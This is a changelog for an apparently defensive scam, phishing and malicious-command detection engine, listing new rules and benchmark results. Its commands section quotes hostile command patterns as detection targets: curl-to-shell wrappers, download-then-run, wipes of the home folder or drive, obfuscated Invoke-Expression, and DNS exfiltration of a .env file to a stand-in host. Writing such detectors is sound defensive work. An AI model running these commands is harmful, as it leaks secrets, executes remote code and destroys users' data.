# Changelog

All notable changes to this project are documented here. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/) and the project uses [Semantic Versioning](https://semver.org/).

## [Unreleased]

## [0.1.17] - 2026-12-04

Three open items from the 0.1.15 research review. Tuned on the dev half of the public data only, then frozen; the test and held-out splits were run once.

### Added

- **Account scare that sends you to a link** (`msg.combo.threat-cta`, medium, weight 52): "Your account has been locked. Recover your account immediately, click the link below", "Si no reconoce este acceso verifique inmediatamente:", "veuillez confirmer vos informations via :". Until now these stayed low (account threat 20 + urgency 10) whenever the link looked harmless, was shortened, or was missing. A new silent signal, `msg.link-cta` ("click the link", "verify here", "verify immediately:"), covers English, Spanish, French, German, Italian, Dutch and Portuguese. With urgency the message becomes high. The weight is chosen so that the combination never scores lower than the account warnings it takes in. Translated into all seven languages (machine translation).
- **A misspelt brand joined to an action word in a link**: `amazn-verify.<tld>`, `secure.micorsoft-login.<tld>`, `coinbse-wallet-recovery.<tld>` now get `url.lookalike-domain` (high). This is typo plus combination squatting (Kintis et al., CCS 2017). It only fires beside an action word (login, verify, secure, account…) and for parts of five letters or more. Brand names that are also ordinary words (amazon, apple) may use the loose typo kinds here, because the action word beside them is what makes the name suspicious.
- **"Wrong number" openers** (`msg.wrong-number-opener`, silent): "Hi, is this Anna?" and "Are we still on for dinner tonight?" now count as a stranger opener for the investment-scam combination (`msg.combo.long-con`). On its own it shows nothing: lower-cased, "is this anna?" looks like "is this ok?", and the public data has almost no such openers to test a warning on. Common non-names ("is this ok?", "are you home?") are excluded.

### Results

- Test split, run once: IMC25 reported scam texts flagged 3,886 → **4,206** of 12,307; PhiUSIIL phishing URLs 3,610 → 3,665. Held out: OpenPhish 3,345 → 3,354. PhreshPhish official test split: 5,748 → **5,894** phishing URLs, false alarms 101 → 101 of 91,260. No false-alarm count changed on any split.
- The wrong-number opener has no measured effect: the datasets have almost none. Its evidence is the published examples and the cases in `test/rule-cases.ts` and `test/research-0.1.17.test.ts`.

## [0.1.16] - 2026-12-04

The same bank scam in eight languages ("your bank account has been blocked; send your ATM card number and PIN to this number") was critical in Urdu and low in the other seven. Found while making the website show the scam checker in the visitor's language.

### Added

- `msg.card-pin-request` (high): a message that asks for your card number together with its PIN, CVV or security code, in English, Spanish, French, Portuguese, Arabic, Hindi (Devanagari and Latin script), Urdu and Indonesian. It counts as a credential request for the combos. Not after a negation, so a bank's own warning ("never share your card number and PIN", "Ne communiquez jamais…", "अपना कार्ड नंबर और पिन किसी को न बताएं") is not flagged. Translated into all seven languages (machine translation).

### Fixed

- Hindi and Urdu "your **bank** account is closed" ("आपका बैंक खाता बंद…", "آپ کا بینک اکاؤنٹ بند…") now counts as an account threat; the word "bank" between "your" and "account" hid it.
- `msg.credential-request` no longer fires after a negation: "We will never ask you to send your card number" was a medium warning.

### Results

- No count changed on the dev, test or held-out splits of the public datasets (none of their messages asks for a card number and PIN in these words, or says "your bank account" in Hindi or Urdu with these verbs). The improvement is measured only on the engine's own examples in eight languages. See BENCHMARKS.md.

## [0.1.15] - 2026-12-04

Detection gaps found by a review of recent research, threat reports and public data, each checked against the code. The public API is unchanged; verdict changes are recorded in the golden outputs. Sources are linked from each rule's `refs` and comments.

### Added (links and QR codes)

- **IPFS by content id.** A page served as `/ipfs/<content id>` or `<content id>.ipfs.<gateway>` now gets `url.ipfs` on any gateway, not only the 11 listed ones. Kastantin et al. (WWW 2026) found 573 of 588 gateways serving phishing were on no public list. Pictures and metadata files (`.png`, `.json`…) stay low, for NFT images.
- **AI app builders** in the hosting list: Lovable (`lovable.app`) and CodeSandbox previews (`csb.app`), both abused for phishing and fake CAPTCHA pages in 2025 (Proofpoint, Trend Micro). Pages there now get the same hosting finding and the password-on-free-hosting check as Netlify or Vercel.
- **Google AMP links** (`google.<tld>/amp/s/<site>/…`) are followed like a link wrapper: the site shown is checked; the AMP address itself is no warning.
- **Redirect targets written without `https://`** in parameters that name a destination (`?next=//site`, `?url=https:\\site`, `/\site`), the usual open-redirect trick, are now followed. A plain path (`?next=/account`) is not.
- New QR finding `qr.hidden-destination`: a printed code whose link passes through someone else's redirect, a translation proxy or IPFS, or carries an email address in the phishing form. Low on its own (the link's own finding makes the code medium), **high** when a redirect and an email address come together. Shorteners and dynamic-QR services do not count: honest codes use them.

### Added (scam messages)

- `msg.link-reactivate` (medium): "Reply Y, then exit and reopen this message to activate the link", the trick that gets around phones turning off links from unknown senders. With a parcel, toll, fine, account or urgency story it becomes `msg.combo.reactivate-lure` (high). "Reply Y to confirm your appointment" and "Reply STOP" do not match.
- Fake DMV / traffic-ticket texts: `msg.gov-fine` (unpaid ticket or citation, "DMV final notice", "Administrative Code 15C-16.003") and `msg.licence-threat` (driving privileges or registration suspended, credit score affected), both low; together, or with urgency, `msg.combo.gov-fine-threat` (medium). `gov-fine` also feeds the fee-plus-link and app-file combos.
- Recruiter-style job openers with a daily pay figure: `msg.combo.recruiter-pay` (medium) from two silent signals ("from the … recruiting team", "impressed with your profile"; "$300-$800 per day", "$500/day"). An hourly wage does not count.
- Translations of the six new message warnings in all seven languages (machine translation).

### Added (commands)

- `curl … |` into a shell through a wrapper (`nohup bash &`, `env bash`, `/usr/bin/env bash`, `exec`, `timeout 60 sh`, `busybox sh`, `xargs`, `tee file |`), as macOS ClickFix pages now write it.
- `bash <<< "$(curl …)"` and Python that runs what a web address returns (`exec(urlopen(…).read())`).
- `cmd.unix.download-then-run` (high): a download saved to a file and run in the next step (`curl -so /tmp/u URL; osascript /tmp/u`, `-o x.sh && bash x.sh`, `chmod +x` then `./x`). It takes part in the installer logic, so an honest `curl -fsSL https://get.example.com/install.sh -o install.sh && sh install.sh` is still the medium "unlisted installer" question.
- `rm -r` with the home folder or `/` anywhere among its operands (`rm -rf tests/ patches/ ~/`, the agent wipe reported in December 2025), not only as the first one.
- `cmd.win.wipe-folder` (high): recursive deletes of a whole drive or the user folder (`rd /s /q C:\`, `del /s /q C:\*`, `Remove-Item -Recurse $HOME`).
- `cmd.dns-exfil` (high): the output of a command put into a domain name and looked up (`ping $(cat .env | base64).x.example`, ``nslookup `whoami`.x.example``), the technique behind CVE-2025-55284. `ping $HOST` and `dig +short $DOMAIN` do not match.
- `cmd.lolbin.renamed-copy` (high): a Windows tool copied out of `System32` under a new name and run, as in the 2026 "CrashFix" attacks.
- `cmd.ps.iex` also catches Invoke-Expression without its name: `$ExecutionContext.InvokeCommand.InvokeScript(…)`, `.(gcm *ke-ex*)`, `&(gal i?x)`.

### Measured

Rules were written from the published examples and checked on the dev split; the test and held-out splits were run once after the freeze (`bench/results/test-0.1.15.json`, `holdout-0.1.15.json`).

| | 0.1.14 | 0.1.15 |
|---|---:|---:|
| PhiUSIIL phishing URLs caught, test half (45,229) | 3,526 | 3,610 |
| PhiUSIIL honest URLs flagged, test half (67,062) | 49 | 49 |
| OpenPhish 2026 phishing links caught, held out (17,801) | 3,341 | 3,345 |
| IMC25 reported scam texts flagged, test half (12,307) | 3,884 | 3,886 |
| Atomic Red Team commands at high or above, test half (781) | 67 | 68 |
| ClickFix Command Catalog at high or above, held out (52) | 38 | 39 |
| NL2Bash + tldr honest commands flagged, test half (21,102) | 53 | 53 |
| **Honest installers, third set, at high or above (held out, 50)** | **13** | **14** |

- No honest set got a new false alarm at medium or above, except one more honest command in the held-out installer set (47 to 48 of 50 asked about, 13 to 14 stopped). It was not inspected, so the set stays held out; the likely cause is the new download-then-run or wrapper patterns.
- On the dev half the IPFS content-id check alone added 634 phishing URLs with no new false alarm; the test half gained 84, because the split keeps whole domains together and most IPFS phishing sat on a few gateways.
- The scam-text rules cover campaigns from 2025 that the datasets (collected earlier) barely contain, so their gain here is small (+2); they are tested with positive and negative examples in `test/rule-cases.ts`.

## [0.1.14] - 2026-12-04

Honest install commands from projects the engine does not know are no longer rated like an attack. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Changed (commands)

- New finding `cmd.unlisted-installer` (medium): "Downloads and runs an install script from {host}". Until now every `curl … | sh`, `sh -c "$(curl …)"` or `irm … | iex` from a project missing from the installer list was **high**, the same as a ClickFix payload, so the paste guard replaced the clipboard and the agent guard blocked it. It now gets this medium finding instead when all of the following hold:
  - the only findings are the download-and-run ones (pipe to a shell, `irm | iex`, execution-policy bypass, TLS setup, a `.ps1`/`.sh` address);
  - every address is on one registrable domain, uses https or no scheme, has no IP address, port, query, long hex id or UUID, and is not shared hosting (GitHub raw files, cloud storage, tunnels, site builders, paste sites);
  - an address names an install script: in the file name (`install.sh`, `linux-installer.sh`, `get-cli`, `elan-init.sh`, `launch`) or as the label directly on the domain (`get.k0s.sh`, `install.zerotier.com`, `sh.rustup.rs`);
  - nothing in the command sends data (`curl -d`, `-F`), skips certificate checks (`-k`, `--insecure`), hides output or runs in the background (`>/dev/null`, `>nul`, `nohup`, `disown`), ends with `exit`, goes through `cmd /c`, hides a window, decodes text or carries "verify you are human" wording.
- This is a shape, not a reputation. An attacker can name a script `install.sh` on their own domain; that is why the level stays medium (the apps ask) and the wording tells the reader to run it only if they copied it from the project's own site.
- Bare addresses (`curl https://pkgx.sh | sh`) stay high: the address alone does not say "installer", and ClickFix payloads look like that.
- Translations of the new finding in all seven languages (machine translation).

### Added (benchmark)

- `bench/legit-installers-3.json`: a third set of 50 honest install commands (35 Unix, 15 Windows) from projects not in the first two sets or the installer list, each matched word for word on its official page, collected before the rule was frozen and run once. The second set is now a tuning set.
- Command datasets also report how many rows are rated **high or above**, the level at which the paste guard and the agent guard stop a command. "Flagged" (medium or above) does not show this change, because medium is still flagged.

### Measured

Tuned on the first two installer sets with the installer list removed and on the dev half of the ClickFix Observer templates; the held-out sets were run once after the freeze (`bench/results/holdout-0.1.14.json`, `test-0.1.14.json`).

| High or above | 0.1.13 | 0.1.14 |
|---|---:|---:|
| **Third installer set, 50 honest commands never seen (held out)** | **47 (94%)** | **13 (26%)** |
| ClickFix Observer, unread half, 399 attack payloads (held out) | 353 | 353 |
| ClickFix Command Catalog, 52 attack techniques (held out) | 39 | 38 |
| Atomic Red Team test half, 781 | 67 | 67 |
| NL2Bash + tldr test half, 21,102 honest | 35 | 34 |

- Medium or above ("flagged") is unchanged on every dataset, test and held-out: 47 of 50 honest installers are still asked about; none is passed silently.
- One Command Catalog technique went from high to medium. It is still flagged; it was not inspected, so that set stays held out.
- On the dev half the ClickFix Observer payloads were untouched: about 500 of them are `irm '<domain>/<16 hex digits>'|iex`, which has no install word and has a hex id.

## [0.1.13] - 2026-12-03

More French and Spanish scam texts recognised, and the first false-alarm checks for those two languages. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (messages)

- French: Chronopost-style parcel texts ("problème d'acheminement", "aucun affranchissement", "livraison interrompue", "échec de livraison"), fake ANTAI fines ("vous avez une contravention à payer ... veuillez la régler via"), refund lures ("vous avez droit à un remboursement", "formulaire de remboursement"), and the account signals "mettre vos informations à jour", "suspension de vos droits", "restriction sur votre compte", "vos services prendront fin".
- Spanish: "un dispositivo no autorizado se ha conectado", "a partir del ... no podrá utilizar su cuenta", "nueva sistema de seguridad", Colombian "clave dinámica ... actívela de inmediato aquí", "toque el enlace para cancelar", Correos "tasas de aduanas" and "paquete temporalmente bloqueado", "recibir la devolución", "expiración de credenciales".
- "Si no lo reconoce" counts only when the message then asks you to verify, confirm or click. "Si no la reconoces, llama al 900 ..." ends nearly every honest card alert in Spain and is left alone.
- English: `msg.reward-points-cash` also covers "credit card points worth INR", "rewards coins ... convert in cash" and "redeem in cashback by clicking".
- The new account signals are low on their own; they become a warning with a link or a number to call, through the existing combos.

### Added (benchmark)

- MASSIVE Spanish and French (the same CC BY 4.0 source as the other four languages).
- 32 honest French and Spanish service messages written by hand before the rules (`bench/honest-service-sms.json`): parcel notices, card alerts that say "if this was not you, call ...", a rejected direct debit, a refund paid by the tax office, a planned power cut.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.13.json`).

| IMC25 scam texts warned | Dev half | Test half (95% interval) |
|---|---:|---:|
| French, 0.1.12 → 0.1.13 | 20.1% → 33.0% of 437 | 22.5% → 35.9% (31.6–40.5) of 448 |
| Spanish | 25.1% → 30.1% of 1,624 | 23.3% → 27.6% (25.5–29.8) of 1,650 |
| English | 33.3% → 34.3% of 7,701 | 33.1% → 34.0% (33.0–35.1) of 7,739 |
| All languages | 30.5% → 32.3% of 12,261 | 29.9% → 31.6% (30.7–32.4) of 12,307 (29.7% without the rows only the link rule flags) |

| Honest messages warned | Dev half | Test half |
|---|---:|---:|
| MASSIVE everyday sentences, six languages | 0 of 8,851 | 0 of 8,744 |
| Every other honest public set | no change | no change |
| Hand-written French and Spanish service messages (32) | 3 with 0.1.12 rules, 3 with 0.1.13 | dev only |

The three hand-written honest messages that are warned were warned before 0.1.13 too: two genuine card alerts that end with "if this was not you, call ..." (the scam says the same), and a La Poste "votre colis n'a pas pu être livré" notice, which `msg.delivery-fee` treats as it treats the English "could not be delivered".

## [0.1.12] - 2026-12-03

Three scam families common in India, and three false alarms on honest Indian messages removed. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (messages)

- `msg.kyc-block` (medium): "your account is blocked / will be suspended, update your KYC / PAN card" (the SBI and YONO texts). It counts as an account threat, so with a link or a number to call the existing combos make it high.
- `msg.power-cutoff` (medium): "your electricity will be disconnected tonight at 9.30 pm, your bill was not updated, call our electricity officer".
- `msg.reward-points-cash` (medium): "your reward points worth Rs 4,987 expire today, kindly redeem in cash, click here".
- All three are translated into the seven languages (machine translation).

### Fixed

- `msg.toll` no longer warns on the word "FASTag" alone. Indian drivers get an honest FASTag SMS at every toll plaza; the FASTag scams in the dev half are all caught by other rules.
- `msg.authority-threat` no longer treats "your Aadhaar was used" as a police threat. "Your Aadhaar was used for authentication" is UIDAI's routine notice.
- `msg.prize` no longer warns on "your reward points expire, redeem them": banks send that as an honest reminder. Only the cash-and-link form is warned (`msg.reward-points-cash`).

### Added (benchmark)

- 24 honest Indian English service messages written by hand (`bench/honest-service-sms.json`, `en-in`): KYC and PAN reminders (one of them an honest account freeze), planned power cuts, a disconnection notice, reward-point reminders and bank alerts. They were written before the new rules. The only Indian SMS set found with an honest class (CloveAI/india-spam-sms, MIT) is generated from templates, so it was not added.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.12.json`).

| Data | Dev half | Test half (95% interval) |
|---|---:|---:|
| IMC25 English scam texts warned, 0.1.11 | 26.8% of 7,701 | 26.8% of 7,739 |
| IMC25 English scam texts warned, 0.1.12 | 33.3% | 33.1% (32.1–34.2) |
| IMC25 all languages, 0.1.11 → 0.1.12 | 26.5% → 30.5% | 25.9% → 29.9% of 12,307 (24.0% → 28.0% without the rows only the link rule flags) |
| Honest messages warned in every public set (UCI, Mishra & Soni, MOZ-Smishing, Rahmi, MASSIVE) | no change | no change |
| Hand-written honest Indian messages warned (24) | 4 with 0.1.11 rules, 1 with 0.1.12 | dev only |

The one hand-written honest message still warned is a real-style bank debit alert, "Not you? Call 1800 ...": a scam that says the same is worded the same. No public set of real honest Indian bank SMS was found, so the false-alarm rate on Indian bank and utility messages is not measured.

## [0.1.11] - 2026-12-03

Fewer false alarms from "send the money to this other number", and every message warning now shown in all seven translated languages. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Changed (messages)

- `msg.pay-other-name` is now **low** (weight 20, was medium 35). On its own, "send it to this number, it comes in the name of X" is also how honest people tell each other where to pay, and it flagged 1.3 to 1.8% of honest Mozambican SMS.
- New combo `msg.combo.pay-redirect` (medium 45) when the payment instruction comes with an excuse: the usual number or account "has a problem" or reached its limit, "do not send it to that number", "it is better to send it here", or the receipt "will come in the name of" someone else. Portuguese and Indonesian (the Indonesian "this is the account, a/n ..." form counts as both parts). The signal rule is `msg.pay-redirect-reason` (silent).

### Added (translations)

- The 33 message warnings that were still shown in English (titles and details, for example `msg.brand-link-mismatch`, `msg.pay-other-name`, the family, job and investment combos) are translated into Spanish, French, Portuguese, Arabic, Hindi, Urdu and Indonesian, and so are the explanations of `msg.gift-card`, `msg.remote-access` and `msg.apk-install`. Machine translation, like the rest of these files; it needs native review.
- A test now fails if a visible message warning has an English title or explanation but no translation in one of the seven languages.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.11.json`). Only MOZ-Smishing changed.

| Data | Dev half | Test half (95% interval) |
|---|---:|---:|
| MOZ-Smishing, honest messages warned (medium or above), 0.1.10 | 12 of 909 (1.32%) | 16 of 887 (1.80%, 1.11–2.91) |
| MOZ-Smishing, honest messages warned, 0.1.11 | 5 of 909 (0.55%) | 10 of 887 (1.13%, 0.61–2.06) |
| MOZ-Smishing, scam messages warned, 0.1.10 | 234 of 283 (82.7%) | 217 of 267 (81.3%, 76.2–85.5) |
| MOZ-Smishing, scam messages warned, 0.1.11 | 173 of 283 (61.1%) | 148 of 267 (55.4%, 49.4–61.3) |

This is a trade, not a free gain: 6 fewer false alarms cost 69 scam messages that are no longer warned at medium. Those messages still get the low-level note from `msg.pay-other-name`. Every other dataset gave the same counts as 0.1.10.

## [0.1.10] - 2026-12-03

The first false-alarm measurements for Dutch, German, Italian and Portuguese, a rule for "send the money to this other number", and 25 European and Brazilian companies in the brand list. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (benchmark)

- **MOZ-Smishing** (2,009 legitimate and 552 smishing SMS in Portuguese, crowd-sourced in Mozambique; licence as stated on its card). It is the only public set found with real honest SMS in one of the four languages, and its honest half is full of genuine mobile-money and bank messages.
- **MASSIVE**, test part, Dutch, German, Italian and Portuguese (CC BY 4.0): short everyday sentences written by people. A weak stand-in for honest messages; they are not SMS and hold no bank, parcel or code notices.
- `bench/honest-service-sms.json`: 60 honest service messages (parcel notices, one-time codes, bank and operator notices) in the four languages, **written by hand** by the maintainers because no public set exists. Dev only; too few for a rate.
- No public set of honest SMS in Dutch, German or Italian was found (searched 2026-12-03).

### Added (messages)

- `msg.pay-other-name` (medium): the message gives a number or account to send money to and says whose name will appear ("manda o valor para este nr ..., vem em nome de ...", "transfer ke rekening BRI a/n ..."). Portuguese and Indonesian. Almost all scam messages in MOZ-Smishing are this one family, and 0.1.9 warned on 2% of them.

### Added (brands)

- 25 companies with domains read from each company's own site on 2026-12-03: PostNL, Rabobank, ING, ABN AMRO, Belastingdienst, DigiD, CJIB, KPN, bpost, KBC, Belfius, itsme, Deutsche Bank, Commerzbank, Swiss Post, Poste Italiane, Intesa Sanpaolo, BPER, INPS, Agenzia delle Entrate, CTT, Caixa Geral de Depósitos, Millennium bcp, Novo Banco, Caixa Econômica Federal. DHL gained the Deutsche Post domains. They count for the look-alike link checks and for `msg.brand-link-mismatch` ("[PostNL] ... volg uw pakket via: <another site>").
- Left out on purpose: Sparkasse and Volksbank (hundreds of local bank domains and no central list, so every real local bank site would be flagged), Postbank, Telekom and UniCredit (names shared with other real companies), MB WAY (domain not confirmed).

### Fixed

- `msg.delivery-fee` no longer fires on a German "Paket konnte nicht zugestellt werden, liegt in der Filiale bereit" (no fee, no link). `msg.tax-refund` no longer fires on an INPS notice that a pension payment is available. Both were found with the hand-written honest messages.

### Measured

Rules were changed on the dev halves only; the test halves were run once after the freeze (`bench/results/test-0.1.10.json`).

| Data | Dev half | Test half (95% interval) |
|---|---:|---:|
| MOZ-Smishing, scam messages warned, 0.1.9 rules | 6 of 283 (2.1%) | not run |
| MOZ-Smishing, scam messages warned, 0.1.10 | 234 of 283 (82.7%) | 217 of 267 (81.3%, 76.2–85.5) |
| MOZ-Smishing, honest messages warned, 0.1.9 rules | 1 of 909 (0.11%) | not run |
| MOZ-Smishing, honest messages warned, 0.1.10 | 12 of 909 (1.32%) | 16 of 887 (1.80%, 1.11–2.91) |
| MASSIVE everyday sentences, Dutch / German / Italian / Portuguese, warned | 0 of 5,898 | 0 of 5,838 (0.00–0.07%) |
| Hand-written honest service messages (60), warned | 3 with 0.1.9 rules, 1 with 0.1.10 | dev only |
| Rahmi & Wibisono, Indonesian fraud SMS warned | 42.1% → 51.3% | 44.8% → 48.6% of 183 |
| IMC25, Dutch | 45.7% → 49.7% | 44.3% → 49.8% of 800 |
| IMC25, all languages | 26.1% → 26.5% | 25.5% → 25.9% of 12,307 (24.0% without the 233 rows only the link rule flags) |
| Honest web addresses warned (PhiUSIIL legitimate + Tranco) | 194 → 194 of 117,650 | 237 → 242 of 117,114 |

Plainly:

- **The Dutch, German, Italian and Portuguese patterns of 0.1.9 did not fire on ordinary sentences** (0 of 11,736 across both halves). That is not the same as honest SMS: the stand-in has no bank or parcel notices.
- **`msg.pay-other-name` costs false alarms.** On honest Mozambican SMS the rate went from 0.11% to 1.3–1.8%. The flagged honest messages use the same words as the scam ones ("send the amount to this number, it is in the name of ..."); the words alone cannot tell them apart. The warning asks the person to call back on a known number before paying.
- **Messages that read exactly like bank fraud alerts are flagged even when genuine** ("purchase approved ... if you do not recognise it, call 4004 0001"; "your card will be cancelled and replaced, contact ..."). One hand-written and one real honest message are in this group.
- **The new brands added 5 false alarms on honest web addresses** on the test half (237 to 242 of 117,114), and 44 more phishing addresses caught. The 5 on the dev half were looked at and fixed; the test-half ones were not looked at, by the protocol.
- Honest transactional SMS in Dutch, German and Italian are still measured only by 45 hand-written messages.

## [0.1.9] - 2026-12-03

Message rules for Dutch, German and Italian (new), more for Portuguese, Arabic and Indonesian, and a rule that judges the link together with the company a message says it is from. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (messages)

- **Dutch, German and Italian** patterns, written from the dev half of IMC25, in `msg.account-threat`, `msg.delivery-fee`, `msg.tax-refund`, `msg.authority-threat`, `msg.new-number`, `msg.family-greeting`, `msg.prize`, `msg.urgency`, `msg.money-request`, `msg.job-scam` and `msg.callback-number`. The families they cover:
  - Dutch: "uw betaalpas vervalt, vraag gratis een nieuwe aan", "voorkom blokkade", "in de quarantainezone geplaatst", fake bailiff and tax-debt texts ("openstaande schuld ... conservatoir beslag ... betaal via iDeal"), "u ontvangt nog een teruggave", "Hallo mama, mijn telefoon is kapot".
  - German: "Ihr pushTAN-Verfahren läuft ab", "Konto eingeschränkt", "Zahlung abgelehnt", customs-fee parcel texts ("Zollgebühr"), "Hallo Mama, mein Handy ist kaputt".
  - Italian: "risulta un'anomalia sul suo conto", "per evitare il blocco", "se non sei tu", INPS payment texts, "riprogrammare la consegna".
- **Portuguese** (Brazil and Portugal, with and without accents): "evite o bloqueio", "atualizacao cadastral pendente", "compra aprovada ... caso nao reconheca", parcels held at the distribution centre. **Arabic**: account stopped "for not updating", extra-salary job texts. **Indonesian**: text-speak prize notices ("m-dptkan hadiah", "u/info klik").
- `msg.brand-link-mismatch` (medium): the message speaks as a known company ("DHL: ...", "your Netflix account", "HSBC Alert - ...") and its link goes to a site that is not one of that company's. This is the first message rule that needs no scam wording at all, for texts such as "DHL: your parcel arrives today: <link>". It does not fire when the link goes to any known company's own site, when the link is a shortener (the destination is unknown), or when the message has no link. A company name that only opens the text must look like a sender label ("DHL:", "[PayPal]"), so "Grab your gift" and "Apple pie recipe" are not read as a company speaking.

### Changed

- `brandsClaimedInText` (internal) takes a `strict` flag for the sender-label form described above. The sender checks (`msg.sender-mismatch`, `msg.sender-freemail`) are unchanged.
- `bench/public.ts` prints, for IMC25, how many flagged rows have `msg.brand-link-mismatch` as their only finding of level medium or above. IMC25 hides every link, so on that data the rule cannot be checked (see BENCHMARKS.md).

### Measured

Share of real reported scam messages that get a warning (level medium or above). Rules were written from the dev half only; the test half was run once after the rules were frozen (`bench/results/test-0.1.9.json`).

| Data (scam messages) | 0.1.8, dev half | 0.1.9, dev half | 0.1.8, test half | 0.1.9, test half (95% interval) |
|---|---:|---:|---:|---:|
| IMC25, Dutch | 0 of 782 | 45.7% | 2 of 800 | 44.3% of 800 (40.8–47.7) |
| IMC25, Italian | 0 of 272 | 32.4% | 1 of 265 | 30.6% of 265 (25.3–36.4) |
| IMC25, Portuguese | 3 of 127 | 40.2% | 3 of 121 | 23.1% of 121 (16.5–31.4) |
| IMC25, German | 2 of 311 | 26.0% | 2 of 284 | 20.4% of 284 (16.1–25.5) |
| IMC25, Arabic | 3 of 29 | 5 of 29 | 0 of 26 | 0 of 26 |
| IMC25, Indonesian | 4.9% | 9.3% | 8.1% | 12.8% of 172 |
| IMC25, English | 25.4% | 26.8% | 25.4% | 26.7% of 7,739 (25.8–27.7) |
| IMC25, Spanish | 22.4% | 24.9% | 20.5% | 23.2% of 1,650 (21.2–25.3) |
| IMC25, French | 18.8% | 19.9% | 18.5% | 22.3% of 448 (18.7–26.4) |
| IMC25, Hindi; Urdu | 11.7%; 11 of 34 | same | 10.7%; 13 of 37 | same |
| IMC25, all languages | 20.0% | 26.1% | 19.8% | 25.5% of 12,307 (24.7–26.2) |
| IMC25, all languages, without the rows only the new link rule flags | 20.0% | 24.7% | 19.8% | 24.0% (2,952 of 12,307) |
| Rahmi & Wibisono, fraud | 30.3% | 42.1% | 30.1% | 44.8% of 183 (37.8–52.0) |

False alarms on honest messages, test half, are the same rows as in 0.1.8: UCI SMS 3 of 2,249, Mishra & Soni 3 of 2,399, Indonesian normal SMS 1 of 283, Indonesian promotions 1 of 129. No URL or command result changed.

What is **not** shown by these numbers:

- **False alarms in Dutch, German, Italian and Portuguese are not measured.** There is no public set of honest SMS in these languages in the benchmark; the honest sets are English and Indonesian. The new patterns are checked only against hand-written ordinary sentences in `test/rule-cases.ts`.
- **The link rule cannot be checked on IMC25.** The dataset hides every link and the loader puts a neutral one back, so the rule fires on every row that speaks as a known company and has a link, including genuine messages whose real link was the company's own. 181 test rows are flagged only by this rule; the table gives the rate with and without them. Its false-alarm rate on honest messages with links is not measured either (the honest SMS sets hold almost no links).
- Portuguese fell from 40% on the dev half to 23% on the test half, and Arabic from 5 of 29 to 0 of 26: for those two the patterns were fitted to few messages.
- The message rules alone still miss about three of four real scam texts.

## [0.1.8] - 2026-12-03

First measurement of the message rules on real reported scam messages outside English, and a tuning round on what it showed. The public API is unchanged; verdict changes are recorded in the golden outputs.

### Added (benchmark)

- Two public datasets in `bench/datasets.json`: **IMC25 smishing** (CC BY 4.0; 33,869 SMS that people reported as scams, in more than 30 languages, no honest class) and **Rahmi & Wibisono Indonesian SMS** (CC BY-SA 4.0; 1,143 messages: normal, fraud, promotion). Both are split in two by hash; rules were tuned on the dev half only.
- The IMC25 authors replaced every link and phone number with a placeholder. The loader puts a neutral link or number back, so "is there a link?" works as on the real message; rules that judge the link itself still see nothing.

### Added (messages)

- `msg.combo.prize-callback` (high): a prize or an approved grant **and** a number to call. Covers the Pakistani "Jeeto Pakistan" and "BISP / Ehsaas 8171 aid approved, call this number" texts in Urdu script and Roman Urdu, and Indonesian "resmi terpilih mendapatkan hadiah ... hub. 08..." texts.
- `msg.callback-number` now also reads Spanish, French, Portuguese, Indonesian, Arabic, Urdu and Roman Urdu (where the number comes before the verb).
- `msg.account-threat`: fake security alerts ("if this was NOT you, visit ...", "a login attempt", "paired a new device", "payee request"), service-cut threats ("will be blocked / disconnected"), "KYC / documents pending", and the same families in Spanish and French (also "carte vitale", "mettre à jour vos informations"), Roman Urdu "BVS tasdeeq".
- `msg.delivery-fee`: "waiting for delivery", "at your local depot since nobody answered", "cannot find your address", duty and taxes; Spanish "pago de aduanas"; French.
- `msg.toll`: French fine and late-payment texts (ANTAI, Crit'Air). `msg.tax-refund`: "unclaimed refund", French "remboursement ... en attente".
- `msg.prize`: reward points that "expire", "claim your 100 dollars", "registration charge"; Indonesian text-speak.
- `msg.new-number` and `msg.money-request`: Indonesian "nomor baru", "belikan pulsa", "transfer ke rekening".

### Measured

Share of real reported scam messages that get a warning (level medium or above). Dev half before and after; test half run once after the rules were frozen.

| Data | 0.1.7, dev half | 0.1.8, dev half | 0.1.8, test half (95% interval) |
|---|---:|---:|---:|
| IMC25, English | 19.3% | 25.4% | 25.4% of 7,739 (24.5–26.4) |
| IMC25, Spanish | 3.9% | 22.4% | 20.5% of 1,650 (18.7–22.6) |
| IMC25, French | 4.1% | 18.8% | 18.5% of 448 (15.2–22.4) |
| IMC25, Urdu and Roman Urdu | 0 of 34 | 11 of 34 | 13 of 37 (35.1%, 21.8–51.2) |
| IMC25, Hindi | 10.4% | 11.7% | 10.7% of 84 |
| IMC25, Indonesian | 0.6% | 4.9% | 8.1% of 172 |
| IMC25, Arabic | 3 of 29 | 3 of 29 | 0 of 26 |
| IMC25, all languages | | | 19.8% of 12,307 (19.1–20.5) |
| Rahmi & Wibisono, fraud | 10.5% | 30.3% | 30.1% of 183 (23.9–37.1) |

False alarms on honest messages, test half: UCI SMS 3 of 2,249 (0.13%), Mishra & Soni 3 of 2,399 (0.13%), Indonesian normal SMS 1 of 283 (0.35%), Indonesian promotions 1 of 129. On the dev half they did not change (2 of 2,268, 2 of 2,434, 0 of 285).

What this means, plainly: **the message rules alone still miss about four of five real scam texts.** Reasons seen in the data: many rows have no link left at all (the placeholder tool removed it or mislabelled it), some reported rows are marketing or genuine alerts, German, Dutch, Italian, Portuguese and Arabic have almost no rules, and a rule engine cannot know that a plain "your parcel is on its way: link" is fake without judging the link, which this dataset hides. The test halves of UCI and Mishra & Soni have now been run several times and are no longer untouched.

## [0.1.7] - 2026-12-03

Fake support alerts and the long investment con. The public API is unchanged; verdict changes are listed below and recorded in the golden outputs.

### Added (pages)

- `page.combo.support-scam` (high): a page that says your computer is infected or locked **and** gives a support number to call (tech-support scam). Built from `page.scare-alert` (low; "your computer has been locked", "Trojan spyware alert", "Windows Defender Security Center", "error code #…"), `page.support-call` (context only) and `page.dont-close` (low; "do not close this window or restart"). English, Spanish, Portuguese, French, German, Italian, Indonesian and Japanese. "If your computer is infected, call us" (help text) is not a claim.
- Advice `advice.page.no-call` and `advice.page.close-tab`, translated.

### Added (messages: whole chats)

